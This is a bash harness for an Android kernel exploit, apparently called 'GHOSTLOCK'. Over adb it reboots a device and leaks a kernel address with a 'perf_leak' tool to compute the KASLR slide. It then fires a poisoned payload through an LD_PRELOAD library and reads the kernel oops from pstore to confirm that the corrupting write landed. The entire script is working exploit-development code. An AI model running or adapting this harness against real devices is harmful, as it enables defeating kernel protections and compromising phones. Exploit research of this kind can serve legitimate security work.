#!/bin/bash
# classify_fire variant: fire with GHOSTLOCK_POISON_R (q1=0xdead0000) and
# report the first oops address: 0xdead0010 => the erase ran on our node.
S="${S:?serial}"
N=${N:-6}
A="timeout 12 adb -s $S"
wait_dev() { for _ in $(seq 1 50); do $A shell true >/dev/null 2>&1 && return 0; sleep 5; done; return 1; }
for r in $(seq 1 "$N"); do
  $A reboot >/dev/null 2>&1
  wait_dev || { echo "r$r nodev"; continue; }
  sleep 8
  ip=""
  for _ in $(seq 1 8); do
    ip=$($A shell "/data/local/tmp/perf_leak 200" 2>/dev/null | grep -E '^IP id=21' | head -1 | sed -E 's/.*ip=//' | tr -d '\r')
    [ -n "$ip" ] && break; sleep 4
  done
  [ -n "$ip" ] || { echo "r$r noip"; continue; }
  sl=$(python3 -c "print('%x' % (0x$ip - 0xffffff800808c148))")
  $A shell "cd /data/local/tmp && env GHOSTLOCK_SLIDE=$sl GHOSTLOCK_PAYLOAD=1 GHOSTLOCK_POISON_R=1 \
      LD_PRELOAD=/data/local/tmp/preload.so timeout -s KILL 8 id </dev/null >/dev/null 2>&1" >/dev/null 2>&1
  sleep 5
  wait_dev >/dev/null 2>&1
  O=$($A shell "grep -A4 'Unable to handle' /sys/fs/pstore/console-ramoops-0 2>/dev/null | head -6" | tr 'a-z' 'A-Z')
  addr=$(echo "$O" | grep -oE 'ADDRESS [0-9A-F]+' | head -1)
  pc=$(echo "$O" | grep -oE 'PC : [A-Z0-9_+X/]+' | head -1)
  echo "r$r slide=$sl | $addr | $pc"
done
